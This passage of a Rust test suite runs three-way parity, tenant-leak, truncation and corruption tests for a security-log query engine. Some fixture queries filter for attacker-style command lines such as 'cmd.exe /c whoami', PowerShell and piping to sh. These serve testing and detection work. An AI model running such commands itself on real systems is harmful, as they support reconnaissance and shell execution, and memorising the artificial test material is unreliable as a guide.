        "* | sort nope, metadata.uid | head 10 | table metadata.uid",
        "* | sort grp, -metadata.uid | head 12 | table metadata.uid, grp",
        "* | sort metadata.uid | head 5 | table metadata.uid",
        "* | sort -metadata.uid | head 5 | table metadata.uid",
        "* | sort metadata.uid | head 5 | tail 2",
        "* | sort metadata.uid | head 0 | table metadata.uid",
        "* | sort time, metadata.uid | head 8 | table metadata.uid, time",
        "* | sort -time, metadata.uid | head 8 | table metadata.uid, time",
        "* | sort metadata.uid | dedup grp | table grp, metadata.uid",
        "* | sort -metadata.uid | dedup grp | table grp, metadata.uid",
        "* | sort metadata.uid | head 5 | where grp=\"a\" | table metadata.uid, grp",
        "* | sort metadata.uid | head 20 | stats count by grp | sort grp",
        "* | stats count as c by grp | sort -c, grp | head 3",
        "* | stats count as c by grp | sort -c | head 2",
        "* | stats count as c by grp | sort c, grp",
        "* | stats sum(bytes) as s by user.name | sort -s, user.name",
        "* | stats count as c by val | sort val",
        "* | stats count as c by val | sort -c, val | head 4",
        "* | stats count as c by user.name | sort user.name",
        "* | top 3 grp",
        "* | rare 3 grp",
        "* | top limit=2 user.name showperc=false",
        "* | top 20 val",
        "* | rare 20 user.name",
        "* | table metadata.uid, grp | sort grp, metadata.uid | head 6",
        "* | eval k=bytes/div | sort -k, metadata.uid | head 6 | table metadata.uid, k",
    ] {
        add("ord", O, q.to_string());
    }
    for q in [
        "* | tail 3",
        "* | head 0",
        "* | head 1000000 | table metadata.uid",
        "* | dedup grp | table grp, metadata.uid",
        "* | dedup grp | table grp",
        "* | dedup user.name | table user.name",
        "* | dedup grp, div | table grp, div",
        "* | dedup val | table val",
        "* | dedup bytes | table bytes",
        "* | dedup nope | table metadata.uid",
        "* | dedup metadata.uid | stats count",
        "* | dedup grp | sort grp | table grp",
        "* | head 5 | where grp=\"a\" | table metadata.uid",
        "* | head 5 | stats count",
        "* | head 200 | stats count",
        "* | eventstats count as c by grp | where c >= 10 | table metadata.uid, c",
        "* | eventstats max(bytes) as m by grp | where bytes=m | table metadata.uid, grp, bytes",
        "* | reverse",
    ] {
        add("ord", U, q.to_string());
    }

    // ---- mixed OCSF versions (ver) ----
    for q in [
        r#"process.cmd_line="cmd.exe /c whoami""#,
        r#"process.command_line="cmd.exe /c whoami""#,
        r#"process.cmd_line contains "powershell""#,
        r#"process.cmd_line icontains "powershell""#,
        r#"process.command_line icontains "powershell""#,
        r#"process.cmd_line=*"#,
        r#"process.cmd_line="""#,
        r#"device.hostname="host-1""#,
        r#"endpoint.host.name="host-1""#,
        r#"device.hostname!="host-1""#,
        r#"src_endpoint.ip="10.0.0.5""#,
        r#"network.src.ip="10.0.0.5""#,
        r#"metadata.version="1.9.0""#,
        r#"metadata.version="2.0.0""#,
        r#"ocsf_version="2.0.0""#,
        r#"ocsf_version="1.9.0""#,
        r#"* | where process.command_line="cmd.exe /c whoami""#,
        r#"* | where process.cmd_line="cmd.exe /c whoami""#,
        r#"* | where endpoint.host.name="host-1""#,
        r#"* | eval c=lower(process.cmd_line) | where c contains "powershell""#,
        r#"* | eval c=lower(process.command_line) | where c contains "powershell""#,
        r#"* | eval h=coalesce(endpoint.host.name, "none") | where h="none""#,
        r#"class_uid=1007"#,
        r#"class_uid!=1007"#,
        r#"class_uid>3000"#,
        r#"class_uid IN (3002, 4001)"#,
        r#"class_uid=1007 OR class_uid=6003"#,
        r#"source_type="r2_c_2""#,
        r#"source_type_id=3"#,
        r#"category_uid=1"#,
    ] {
        add("ver", F, q.to_string());
    }
    for q in [
        "* | stats count by device.hostname",
        "* | stats count by endpoint.host.name",
        "* | stats count by process.cmd_line",
        "* | stats count by process.command_line",
        "* | stats count by src_endpoint.ip",
        "* | stats count by ocsf_version",
        "* | stats count by metadata.version",
        "* | stats count, dc(src_endpoint.ip) by class_uid",
        "* | stats dc(device.hostname) as d1, dc(endpoint.host.name) as d2, dc(process.cmd_line) as d3",
        "* | table metadata.uid, process.cmd_line, process.command_line, device.hostname, endpoint.host.name",
        "* | table metadata.uid, src_endpoint.ip, network.src.ip, metadata.version, ocsf_version",
        "* | stats count",
        "* | stats count by class_uid",
        "* | stats count by source_type",
        "class_uid=1007 | stats count",
        "* | stats count by class_uid, ocsf_version",
        "* | dedup device.hostname | table device.hostname",
        "* | top 10 device.hostname",
        "* | rename device.hostname as h | stats count by h",
        "* | eval h=device.hostname | stats count by h",
        "* | eval h=endpoint.host.name | stats count by h",
    ] {
        add("ver", U, q.to_string());
    }

    // ---- case, keyword, regex, wildcard, CIDR (txt) ----
    for q in [
        r#"user.name="alice""#,
        r#"user.name="Alice""#,
        r#"user.name=ALICE"#,
        r#"user.name contains "LIC""#,
        r#"user.name icontains "LIC""#,
        r#"user.name~="LIC""#,
        r#"user.name contains "lic""#,
        r#"user.name="ünïcode-ñ""#,
        r#"user.name icontains "ÜNÏ""#,
        r#"user.name="日本語ユーザー""#,
        r#"error"#,
        r#""error""#,
        r#"ERROR"#,
        r#""disk full""#,
        r#""DISK FULL""#,
        r#"terror"#,
        r#"err"#,
        r#"größe"#,
        r#"GRÖSSE"#,
        r#"GRÖßE"#,
        r#"日本語"#,
        r#"alice"#,
        r#"error OR bob"#,
        r#"error NOT terror"#,
        r#"NOT error"#,
        r#"1007"#,
        r#"T1059"#,
        r#"Persistence"#,
        r#""10.0.0.5""#,
        r#"whoami"#,
        r#"message=/error/"#,
        r#"message=/error/i"#,
        r#"message=/(?i)ERROR/"#,
        r#"message=/^error$/"#,
        r#"message=/^$/"#,
        r#"message=/./"#,
        r#"message=~"^Error""#,
        r#"message matches "disk\s+full""#,
        r#"message!=/error/"#,
        r#"NOT message=/error/i"#,
        r#"user.name=/ünï/i"#,
        r#"user.name=/^.{5}$/"#,
        r#"user.name=/\p{Han}/"#,
        r#"message=/line.error/"#,
        r#"message=/(?s)multi.line/"#,
        r#"user.name="ali*""#,
        r#"user.name=A*"#,
        r#"user.name="*LIC*""#,
        r#"user.name="?lice""#,
        r#"user.name="*""#,
        r#"user.name!="*""#,
        r#"device.hostname="host-?""#,
        r#"process.cmd_line="a*b?c literal""#,
        r#"process.cmd_line="*whoami""#,
        r#"user.name!="ali*""#,
        r#"user.name like "ali%""#,
        r#"user.name like "_lice""#,
        r#"user.name startswith "Ali""#,
        r#"user.name istartswith "ali""#,
        r#"process.cmd_line endswith ".exe -nop""#,
        r#"process.cmd_line iendswith ".EXE -NOP""#,
        r#"message contains "C:\\Windows""#,
        r#"message contains "line error""#,
        r#"message contains "=""#,
        r#"process.cmd_line contains "|sh""#,
        r#"process.cmd_line contains "café""#,
        r#"process.cmd_line icontains "CAFÉ""#,
        r#"src_endpoint.ip="10.0.0.0/24""#,
        r#"src_endpoint.ip="10.0.*""#,
        r#"src_endpoint.ip IN ("10.0.0.5", "8.8.8.8")"#,
        r#"src_endpoint.ip NOT IN ("10.0.0.5", "8.8.8.8")"#,
        r#"src_endpoint.ip IN ()"#,
        r#"* | where cidr_match("10.0.0.0/24", src_endpoint.ip)"#,
        r#"* | where cidrmatch("10.0.0.0/23", src_endpoint.ip)"#,
        r#"* | where cidr_match(src_endpoint.ip, "10.0.0.0/24")"#,
        r#"* | where cidr_match("2001:db8::/32", src_endpoint.ip)"#,
        r#"* | where cidr_match("0.0.0.0/0", src_endpoint.ip)"#,
        r#"* | eval p=is_private_ip(src_endpoint.ip) | where p="true""#,
        r#"* | where is_rfc1918(src_endpoint.ip)"#,
        r#"* | where NOT is_rfc1918(src_endpoint.ip)"#,
        r#"* | where message contains "ERROR""#,
        r#"* | where message icontains "ERROR""#,
        r#"* | where message="error""#,
        r#"* | where message="ERROR""#,
        r#"* | where message=/error/"#,
        r#"* | where user.name="ali*""#,
        r#"* | where contains(message, "error")"#,
        r#"* | where match(message, "^error")"#,
        r#"* | where like(user.name, "ali%")"#,
        r#"* | where startswith(user.name, "Ali")"#,
        r#"* | where user.name IN ("alice", "bob")"#,
        r#"* | where error"#,
        r#"* | search error"#,
    ] {
        add("txt", F, q.to_string());
    }
    for q in [
        "* | eval v=ip_version(src_endpoint.ip) | stats count by v",
        "* | eval p=is_private_ip(src_endpoint.ip) | stats count by p",
        "* | eval d=extract_domain(process.cmd_line), e=entropy(user.name) | table metadata.uid, d, e",
        "* | eval b=base64_encode(user.name), x=defang(src_endpoint.ip), t=trim(message) | table metadata.uid, b, x, t",
    ] {
        add("txt", U, q.to_string());
    }

    // ---- time range edges and timechart buckets (tim) ----
    let e = BASE + H;
    for q in [
        format!("time>={e}"),
        format!("time>{e}"),
        format!("time<={e}"),
        format!("time<{e}"),
        format!("time={e}"),
        format!("time!={e}"),
        format!("time>={e} time<{}", BASE + 2 * H),
        format!("time>={e} time<={}", BASE + 2 * H),
        format!("event_time_ms>={e}"),
        format!("event_time_ms<{e}"),
        format!("_time>={e}"),
        format!("time>={}", BASE + 3 * H),
        format!("time>{}", BASE + 3 * H),
        format!("time<{BASE}"),
        format!("time<={BASE}"),
        format!("* | where time>={e}"),
        format!("* | where time<{e}"),
        format!("* | where event_time_ms>={e} AND event_time_ms<{}", BASE + 2 * H),
        format!("NOT time>={e}"),
        format!("time>={e} OR grp=\"a\""),
    ] {
        add("tim", F, q);
    }
    for q in [
        "* | timechart span=1h count".to_string(),
        "* | timechart span=1h count by grp".to_string(),
        "* | timechart span=1d count".to_string(),
        "* | timechart span=30m sum(bytes), dc(user.name)".to_string(),
        "* | timechart span=1h count by class_uid".to_string(),
        "* | timechart span=1ms count | where count > 1".to_string(),
        "* | timechart span=7m count".to_string(),
        "* | timechart span=1w count".to_string(),
        "* | timechart span=1h avg(val), min(val), max(val)".to_string(),
        format!("time>={e} time<{} | timechart span=1h count", BASE + 2 * H),
        format!("time>={e} | stats count, min(time) as mn, max(time) as mx"),
        format!("time<{e} | stats count, min(time) as mn, max(time) as mx"),
        "* | stats min(time) as mn, max(time) as mx, dc(time) as d".to_string(),
        "* | eval hr=date_trunc(\"hour\", time) | stats count by hr".to_string(),
    ] {
        add("tim", U, q);
    }

    // ---- stats functions (agg) ----
    for q in [
        "* | stats count, sum(bytes), avg(bytes), min(bytes), max(bytes), dc(bytes)",
        "* | stats min(user.name), max(user.name)",
        "* | stats min(val), max(val), sum(val), avg(val), dc(val), count(val)",
        "* | stats count(nope), dc(nope), sum(nope), min(nope), max(nope), avg(nope)",
        "* | stats dc(user.name) by grp",
        "* | stats count(user.name) as c, dc(user.name) as d",
        "* | stats count(grp) as c, dc(grp) as d",
        "* | stats avg(bytes) by grp, div",
        "* | stats sum(bytes) as s by div",
        "* | stats sum(div) as s, avg(div) as a, count(div) as c",
        "* | stats min(message) as mn, max(message) as mx by class_uid",
        "* | stats first(user.name)",
        "* | stats last(user.name)",
        "* | stats values(grp)",
        "* | stats list(grp)",
        "* | stats p95(bytes)",
        "* | stats median(bytes)",
        "* | stats perc50(bytes)",
        "* | stats stdev(bytes)",
        "* | stats earliest(time), latest(time)",
        "* | stats sum(bytes) as s | eval t=s+1",
        "* | stats count by grp | eval d=count*2 | where d>4",
        "* | stats count as número by grp",
        "* | stats count by user.name | where user.name=\"alice\"",
        "* | stats count by user.name | where count>=8",
        "* | rename user.name as who | stats count by who",
        "* | stats count as c, sum(bytes) as s by grp | eval r=s/c | table grp, r",
        "* | stats count by grp, user.name, div, class_uid",
        "* | stats count by grp | stats count",
        "* | stats count by grp | stats sum(count) as total",
        "* | stats max(bytes) as m | where m>1000",
        "* | stats count AS C BY grp",
        "* | stats count(*) by grp",
        "* | stats count() by grp",
        "* | stats dc(val) as d by grp | where d>2",
        "* | stats mean(bytes) as m, distinct_count(grp) as d",
    ] {
        add("agg", U, q.to_string());
    }

    // ---- follow-ups found by the first runs (fup) ----
    for q in [
        r#"* | eval y=val*2 | where y="10""#,
        r#"* | eval y=val*2 | where y>=10"#,
        r#"* | eval y=1 | where y=1"#,
        r#"* | eval y=1.5 | where y=1.5"#,
        r#"* | eval y="1" | where y=1"#,
        r#"* | eval y=bytes+0 | where y=100"#,
        r#"* | eval y=len(grp) | where y=1"#,
        r#"* | where bytes > 100 AND div > 0"#,
        r#"* | where bytes>100"#,
        r#"bytes>100 div>0"#,
        r#"* | eval r=bytes/div | where r>10"#,
        r#"* | eval r=bytes+val | where r>100"#,
        r#"attacks.tactics.name="Persistence""#,
        r#"attacks.tactics.name="persistence""#,
        r#"attacks.tactics.name!="Persistence""#,
        r#"attacks.tactics.name=*"#,
        r#"attacks.tactics.name="""#,
        r#"attacks.technique.uid="T1059""#,
        r#"attacks.tactics.uid="TA0003" attacks.tactics.name="Persistence""#,
        r#"attacks.tactics.name="Persistence" attacks.tactics.name="Defense Evasion""#,
        r#"attacks[].technique.uid="T1053""#,
        r#"attacks[].technique.uid!="T1053""#,
        r#"user.name=/ALICE/"#,
        r#"user.name=/alice/"#,
        r#"process.cmd_line=/powershell/"#,
        r#"* | where match(user.name, "ALICE")"#,
    ] {
        add("fup", F, q.to_string());
    }
    for q in [
        "* | eval y=val*2 | where y=10 | stats count",
        "* | eval y=bytes-bytes | where y=0 | stats count",
        "* | eval y=bytes/div | where y=0 | stats count",
        "* | eval y=if(bytes>100 AND div>0, 1, 0) | where y=1 | stats count",
        "* | eval y=if(bytes>100, 1, 0) | stats sum(y) as hits",
        "* | eval y=1 | where y=1 | stats count",
        "* | stats count as c by grp | where c=11",
        "* | stats count as c by grp | where c>=11",
        "* | stats sum(bytes) as s by grp | where s=0",
        "* | table metadata.uid, val",
        "* | table metadata.uid, bytes, div, grp, user.name",
        "* | table metadata.uid, unmapped.mixed, attacks",
        "* | table metadata.uid, attacks.tactics.name, attacks[].technique.uid, time",
        "* | stats count by attacks[].technique.uid",
        "* | eventstats max(bytes) as m by grp | table metadata.uid, grp, bytes, m",
        "* | eventstats count as c by grp | table metadata.uid, grp, c",
    ] {
        add("fup", U, q.to_string());
    }

    // ---- UDM alias names (udm; R1 A3.9) ----
    for q in [
        r#"src_ip="10.0.0.5""#,
        r#"* | where src_ip="10.0.0.5""#,
        r#"user="alice""#,
        r#"* | where user="alice""#,
        r#"dest_ip=*"#,
        r#"* | where command_line contains "whoami""#,
        r#"command_line contains "whoami""#,
        r#"src_host="host-1""#,
        r#"* | eval u=user | where u="alice""#,
    ] {
        add("udm", F, q.to_string());
    }
    for q in [
        "* | stats count by user",
        "* | stats count by src_ip",
        "* | eval u=user | stats count by u",
        "* | table metadata.uid, user, src_ip, command_line",
    ] {
        add("udm", U, q.to_string());
    }

    v
}

/// Pairs of filter queries that must return the same set on every path (boolean identities).
const EQUIV: &[(&str, &str)] = &[
    (r#"NOT (grp="a" OR val=5)"#, r#"grp!="a" AND val!=5"#),
    (r#"NOT (grp="a" AND val=5)"#, r#"grp!="a" OR val!=5"#),
    (r#"NOT NOT grp="a""#, r#"grp="a""#),
    (r#"val!="5""#, r#"NOT val="5""#),
    (r#"* | where NOT (grp="a" OR val=5)"#, r#"* | where grp!="a" AND val!=5"#),
    (r#"NOT (grp="a" OR val=5)"#, r#"* | where NOT (grp="a" OR val=5)"#),
    (r#"attacks[].tactics[].name!="Persistence""#, r#"NOT attacks[].tactics[].name="Persistence""#),
    (r#"attacks[].tactics[].name="Persistence""#, r#"* | where attacks[].tactics[].name="Persistence""#),
    (r#"process.cmd_line="cmd.exe /c whoami""#, r#"process.command_line="cmd.exe /c whoami""#),
    (r#"device.hostname="host-1""#, r#"endpoint.host.name="host-1""#),
    (r#"src_endpoint.ip="10.0.0.5""#, r#"network.src.ip="10.0.0.5""#),
    (r#"process.command_line="cmd.exe /c whoami""#, r#"* | where process.command_line="cmd.exe /c whoami""#),
    (r#"message=/error/i"#, r#"message=/(?i)ERROR/"#),
    (r#"user.name icontains "LIC""#, r#"user.name~="LIC""#),
    (r#"val=5"#, r#"* | where val = 5"#),
    (r#"val>5"#, r#"* | where val > 5"#),
];

// ------------------------------------------------------------------------------------------
// The differential test
// ------------------------------------------------------------------------------------------

fn new_engine() -> Arc<QueryEngine> {
    Arc::new(QueryEngine::new(DuckDbConfig {
        memory_limit: "256MB".to_string(),
        threads: 2,
        ..DuckDbConfig::default()
    }))
}

struct Outcome {
    id: String,
    kind: Kind,
    q: String,
    g1: PathOut,
    g2: PathOut,
    t0: PathOut,
    verdict: &'static str,
    unstable: Vec<&'static str>,
    leak: bool,
}

fn out_has_leak(p: &PathOut) -> bool {
    match p {
        PathOut::Rows { strict, .. } => strict
            .iter()
            .any(|r| r.contains("GLOBEX_LEAK") || r.contains("\"metadata.uid\":\"g") || (r.len() == 4 && r.starts_with('g'))),
        _ => false,
    }
}

fn same_rows(a: &PathOut, b: &PathOut) -> bool {
    match (a, b) {
        (PathOut::Rows { strict: x, .. }, PathOut::Rows { strict: y, .. }) => x == y,
        (PathOut::Err(_), PathOut::Err(_)) => true,
        _ => false,
    }
}

#[test]
fn r2_bug_three_way_parity() {
    spawn_global_watchdog(15 * 60);
    let tmp = tempfile::tempdir().unwrap();
    let ds = build_dataset(tmp.path());
    let segs = Arc::new(ds.segs.clone());
    let acme = Arc::new(ds.acme.clone());
    let scope = acme_scope();
    let mut engine = new_engine();
    println!(
        "R2C dataset: {} segments, {} acme rows, {} globex rows, BASE={BASE} H={H}",
        segs.len(),
        acme.len(),
        ds.globex_rows
    );
    for (i, r) in acme.iter().enumerate() {
        println!("R2C DATA {i:02} v={} {}", r.ocsf_version.as_str(), r.payload);
    }
    // Control: the globex segment is readable without a tenant scope (so the leak check means something).
    match exec_gear(&engine, &segs, "* | stats count", false, &RbacScope::default()) {
        Guarded::Done(Ok(raw)) => println!("R2C control unrestricted `* | stats count` -> {:?}", raw.rows),
        Guarded::Done(Err(e)) => println!("R2C control unrestricted -> ERR {e}"),
        _ => println!("R2C control unrestricted -> crash/hang"),
    }

    let only = std::env::var("R2_C_ONLY").ok();
    let table = query_table();
    println!("R2C query table size: {}", table.len());
    let mut outs: Vec<Outcome> = Vec::new();
    let mut hangs = 0usize;

    for qd in table {
        if let Some(o) = &only {
            if !qd.id.contains(o.as_str()) {
                continue;
            }
        }
        println!("RUN {} {:?} :: {}", qd.id, qd.kind, qd.q);
        let _ = std::io::stdout().flush();
        if hangs >= 4 {
            println!("  skipped: too many hangs already");
            continue;
        }
        let gear_q = if qd.kind == Kind::Filter {
            format!("{} | table metadata.uid", qd.q)
        } else {
            qd.q.clone()
        };
        let planned = match run_guarded(
            {
                let gq = gear_q.clone();
                move || parse_and_optimize(&gq).map(|p| format!("{:?}", p.gear)).map_err(|e| short(&format!("{e:#}"), 300))
            },
            per_query_timeout(),
        ) {
            Guarded::Done(Ok(g)) => g,
            Guarded::Done(Err(e)) => format!("parse-error: {e}"),
            Guarded::Panic(m) => format!("PARSE PANIC: {m}"),
            Guarded::Hang => {
                hangs += 1;
                "PARSE HANG".to_string()
            }
        };
        let mut unstable = Vec::new();

        // G1 (auto dispatch), twice
        let a1 = gear_out(exec_gear(&engine, &segs, &gear_q, false, &scope), qd.kind);
        let a1b = gear_out(exec_gear(&engine, &segs, &gear_q, false, &scope), qd.kind);
        if matches!(a1, PathOut::Hang) || matches!(a1b, PathOut::Hang) {
            hangs += 1;
            engine = new_engine();
        }
        if !same_rows(&a1, &a1b) && !matches!(a1, PathOut::Hang | PathOut::Panic(_)) {
            unstable.push("auto");
        }
        // G2 (forced), twice
        let g2 = gear_out(exec_gear(&engine, &segs, &gear_q, true, &scope), qd.kind);
        let g2b = gear_out(exec_gear(&engine, &segs, &gear_q, true, &scope), qd.kind);
        if matches!(g2, PathOut::Hang) || matches!(g2b, PathOut::Hang) {
            hangs += 1;
            engine = new_engine();
        }
        if !same_rows(&g2, &g2b) && !matches!(g2, PathOut::Hang | PathOut::Panic(_)) {
            unstable.push("g2");
        }
        // Auto dispatch counts as Gear-1 only when it really ran natively.
        let g1 = match &a1 {
            PathOut::Rows { gear, .. } if gear.contains("duckdb") => {
                PathOut::Na(format!("auto ran {gear}; plan={planned}"))
            }
            PathOut::Err(e) if planned.contains("Gear2") => PathOut::Na(format!("plan={planned}; auto err: {}", short(e, 80))),
            other => other.clone(),
        };
        let t0 = if qd.kind == Kind::Filter {
            match exec_tier0(&qd.q, &acme) {
                Guarded::Done(Ok(uids)) => PathOut::Rows {
                    strict: uids.clone(),
                    loose: uids,
                    truncated: false,
                    gear: String::new(),
                    cols: vec!["metadata.uid".to_string()],
                    sql: None,
                },
                Guarded::Done(Err(e)) if e.starts_with("NA:") => PathOut::Na(e),
                Guarded::Done(Err(e)) => PathOut::Err(e),
                Guarded::Panic(m) => PathOut::Panic(m),
                Guarded::Hang => {
                    hangs += 1;
                    PathOut::Hang
                }
            }
        } else {
            PathOut::Na("not filter-kind".to_string())
        };
        let v = verdict(&[("g1", &g1), ("g2", &g2), ("t0", &t0)]);
        let leak = out_has_leak(&g1) || out_has_leak(&g2) || out_has_leak(&a1);
        println!(
            "  -> {v}{}{} | g1 {} | g2 {} | t0 {}",
            if unstable.is_empty() { String::new() } else { format!(" UNSTABLE{unstable:?}") },
            if leak { " TENANT-LEAK" } else { "" },
            g1.summary(),
            g2.summary(),
            t0.summary()
        );
        let _ = std::io::stdout().flush();
        outs.push(Outcome { id: qd.id, kind: qd.kind, q: qd.q, g1, g2, t0, verdict: v, unstable, leak });
    }

    // ---- summary table ----
    println!("\n===== R2C PARITY TABLE =====");
    println!("id | kind | verdict | g1 | g2 | t0 | query");
    for o in &outs {
        println!(
            "{} | {:?} | {}{}{} | {} | {} | {} | {}",
            o.id,
            o.kind,
            o.verdict,
            if o.unstable.is_empty() { String::new() } else { format!("+UNSTABLE{:?}", o.unstable) },
            if o.leak { "+LEAK" } else { "" },
            o.g1.summary(),
            o.g2.summary(),
            o.t0.summary(),
            o.q
        );
    }
    let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
    for o in &outs {
        *counts.entry(o.verdict).or_insert(0) += 1;
    }
    println!("\nR2C verdict counts: {counts:?} total={}", outs.len());

    // ---- details ----
    println!("\n===== R2C DETAILS (everything that is not MATCH / SINGLE) =====");
    for o in &outs {
        let dump_all = std::env::var("R2_C_DUMP").is_ok();
        let interesting = dump_all || !matches!(o.verdict, "MATCH" | "SINGLE") || !o.unstable.is_empty() || o.leak;
        if !interesting {
            continue;
        }
        println!("\n--- {} [{}] {:?} :: {}", o.id, o.verdict, o.kind, o.q);
        if !o.unstable.is_empty() {
            println!("    UNSTABLE between two identical runs on: {:?}", o.unstable);
        }
        let max_rows = if o.verdict == "ALL-ERR" { 0 } else { 100 };
        print_path_detail("g1", &o.g1, max_rows);
        print_path_detail("g2", &o.g2, max_rows);
        print_path_detail("t0", &o.t0, max_rows);
        if matches!(o.verdict, "DIVERGE") {
            print_set_diff("g1", &o.g1, "g2", &o.g2);
            print_set_diff("g1", &o.g1, "t0", &o.t0);
            print_set_diff("g2", &o.g2, "t0", &o.t0);
        }
    }

    // ---- boolean identity pairs ----
    println!("\n===== R2C EQUIVALENCE PAIRS =====");
    let mut equiv_fail = 0usize;
    let find = |q: &str| outs.iter().find(|o| o.q == q);
    for (a, b) in EQUIV {
        let (Some(oa), Some(ob)) = (find(a), find(b)) else {
            println!("EQUIV skipped (query not in table or filtered): {a} <=> {b}");
            continue;
        };
        for (name, pa, pb) in [("g1", &oa.g1, &ob.g1), ("g2", &oa.g2, &ob.g2), ("t0", &oa.t0, &ob.t0)] {
            if pa.is_na() || pb.is_na() {
                continue;
            }
            let ok = match (pa, pb) {
                (PathOut::Rows { loose: x, .. }, PathOut::Rows { loose: y, .. }) => x == y,
                _ => false,
            };
            if !ok {
                equiv_fail += 1;
                println!("EQUIV-FAIL [{name}] {a}  <=>  {b}");
                println!("    left : {}", pa.summary());
                println!("    right: {}", pb.summary());
                print_set_diff("left", pa, "right", pb);
            }
        }
    }
    println!("R2C equivalence failures: {equiv_fail}");

    let diverge: Vec<&Outcome> = outs.iter().filter(|o| o.verdict == "DIVERGE").collect();
    let errmis: Vec<&Outcome> = outs.iter().filter(|o| o.verdict == "ERR-MISMATCH").collect();
    let crash: Vec<&Outcome> = outs.iter().filter(|o| o.verdict == "CRASH").collect();
    let unstable: Vec<&Outcome> = outs.iter().filter(|o| !o.unstable.is_empty()).collect();
    let leaks: Vec<&Outcome> = outs.iter().filter(|o| o.leak).collect();
    println!(
        "\nR2C FINAL: queries={} diverge={} err_mismatch={} crash_or_hang={} unstable={} tenant_leak={} equiv_fail={} type_only={} all_err={}",
        outs.len(),
        diverge.len(),
        errmis.len(),
        crash.len(),
        unstable.len(),
        leaks.len(),
        equiv_fail,
        outs.iter().filter(|o| o.verdict == "TYPE-ONLY").count(),
        outs.iter().filter(|o| o.verdict == "ALL-ERR").count(),
    );
    let _ = std::io::stdout().flush();
    assert!(
        diverge.is_empty() && errmis.is_empty() && crash.is_empty() && leaks.is_empty() && equiv_fail == 0,
        "three-way parity broken: {} diverging, {} one-sided errors, {} crashes/hangs, {} tenant leaks, {} boolean-identity failures (ids: {:?})",
        diverge.len(),
        errmis.len(),
        crash.len(),
        leaks.len(),
        equiv_fail,
        diverge.iter().chain(errmis.iter()).chain(crash.iter()).map(|o| o.id.as_str()).collect::<Vec<_>>()
    );
}

// ------------------------------------------------------------------------------------------
// R1 A3.4: is every engine-side truncation flagged?
// ------------------------------------------------------------------------------------------

#[test]
fn r2_bug_truncation_always_flagged() {
    spawn_global_watchdog(10 * 60);
    let tmp = tempfile::tempdir().unwrap();
    let ds = build_dataset(tmp.path());
    let segs = Arc::new(ds.segs.clone());
    let scope = acme_scope();
    let full = new_engine();
    let limited = Arc::new(
        QueryEngine::new(DuckDbConfig {
            memory_limit: "256MB".to_string(),
            threads: 2,
            ..DuckDbConfig::default()
        })
        .with_result_limit(7),
    );
    let queries = [
        "* | table metadata.uid",
        "* | stats count by metadata.uid",
        "* | sort metadata.uid | table metadata.uid",
        "* | sort metadata.uid | head 50 | table metadata.uid",
        "* | dedup metadata.uid | table metadata.uid",
        "* | timechart span=1m count",
        "* | top 50 metadata.uid",
        "* | rare 50 metadata.uid",
        "* | eval y=bytes+1 | table metadata.uid, y",
        "* | eventstats count as c by grp | table metadata.uid, c",
        "* | stats count by metadata.uid | sort -count | head 60",
        "* | head 50 | table metadata.uid",
        "*",
    ];
    let mut bad = Vec::new();
    println!("query | path | full_rows | limited_rows | truncated_flag | verdict");
    for q in queries {
        for forced2 in [false, true] {
            let name = if forced2 { "g2" } else { "auto" };
            println!("RUN trunc {name} :: {q}");
            let _ = std::io::stdout().flush();
            let f = exec_gear(&full, &segs, q, forced2, &scope);
            let l = exec_gear(&limited, &segs, q, forced2, &scope);
            match (f, l) {
                (Guarded::Done(Ok(fr)), Guarded::Done(Ok(lr))) => {
                    let silent = lr.rows.len() < fr.rows.len() && !lr.truncated;
                    let v = if silent {
                        "SILENT-TRUNCATION"
                    } else if lr.rows.len() < fr.rows.len() {
                        "flagged"
                    } else {
                        "not truncated"
                    };
                    println!(
                        "{q} | {name}[{}] | {} | {} | {} | {v}",
                        lr.gear,
                        fr.rows.len(),
                        lr.rows.len(),
                        lr.truncated
                    );
                    if silent {
                        bad.push(format!("{name}: {q} ({} of {} rows, truncated=false)", lr.rows.len(), fr.rows.len()));
                    }
                }
                (Guarded::Done(fr), Guarded::Done(lr)) => {
                    println!(
                        "{q} | {name} | full={} | limited={} | - | error",
                        fr.as_ref().map(|r| r.rows.len().to_string()).unwrap_or_else(|e| format!("ERR {e}")),
                        lr.as_ref().map(|r| r.rows.len().to_string()).unwrap_or_else(|e| format!("ERR {e}")),
                    );
                }
                _ => {
                    println!("{q} | {name} | crash or hang");
                    bad.push(format!("{name}: {q} crashed or hung"));
                }
            }
        }
    }
    assert!(bad.is_empty(), "silent truncation at result_limit=7: {bad:#?}");
}

// ------------------------------------------------------------------------------------------
// R1 A3.2: a corrupt stripe must fail the query, never return a short answer.
// ------------------------------------------------------------------------------------------

#[test]
fn r2_bug_corrupt_stripe_never_silently_short() {
    spawn_global_watchdog(10 * 60);
    let tmp = tempfile::tempdir().unwrap();
    let total = 600usize;
    let recs: Vec<OcsfRecord> = (0..total)
        .map(|i| build(i, &format!("k{i:04}"), 1007, OcsfVersion::V1_10, 1, false))
        .collect();
    let good = tmp.path().join("good.seg");
    write_segment_atomic_with_sidecar(
        &good,
        recs,
        WriterConfig {
            segment_id: "c_corrupt".to_string(),
            tenant_id: "acme".to_string(),
            stripe_rows: 64,
            ..WriterConfig::default()
        },
    )
    .unwrap();
    let bytes = std::fs::read(&good).unwrap();
    println!("R2C corrupt: segment bytes={} rows={total}", bytes.len());
    let scope = acme_scope();
    let queries = [
        "* | stats count by user.name",
        "* | stats count",
        "* | table metadata.uid",
        "* | stats count by grp | sort grp",
        "error | stats count",
    ];
    // Baseline row totals from the intact file.
    let engine = new_engine();
    let good_segs = Arc::new(vec![Arc::new(SegmentReader::open_local(&good).unwrap())]);
    let mut baseline: BTreeMap<(String, bool), String> = BTreeMap::new();
    for q in queries {
        for forced2 in [false, true] {
            if let Guarded::Done(Ok(raw)) = exec_gear(&engine, &good_segs, q, forced2, &scope) {
                let mut rows: Vec<String> = raw.rows.iter().map(loose_row).collect();
                rows.sort();
                baseline.insert((q.to_string(), forced2), rows.join("\n"));
            }
        }
    }
    let mut bad = Vec::new();
    let mut n_err = 0usize;
    let mut n_same = 0usize;
    let fractions = [0.02f64, 0.08, 0.15, 0.25, 0.35, 0.45, 0.55, 0.65, 0.75, 0.85, 0.93, 0.98];
    for (k, frac) in fractions.iter().enumerate() {
        for mode in ["flip", "zero"] {
            let mut b = bytes.clone();
            let at = ((b.len() as f64) * frac) as usize;
            let end = (at + 24).min(b.len());
            for x in &mut b[at..end] {
                *x = if mode == "flip" { !*x } else { 0 };
            }
            let p = tmp.path().join(format!("bad_{k}_{mode}.seg"));
            std::fs::write(&p, &b).unwrap();
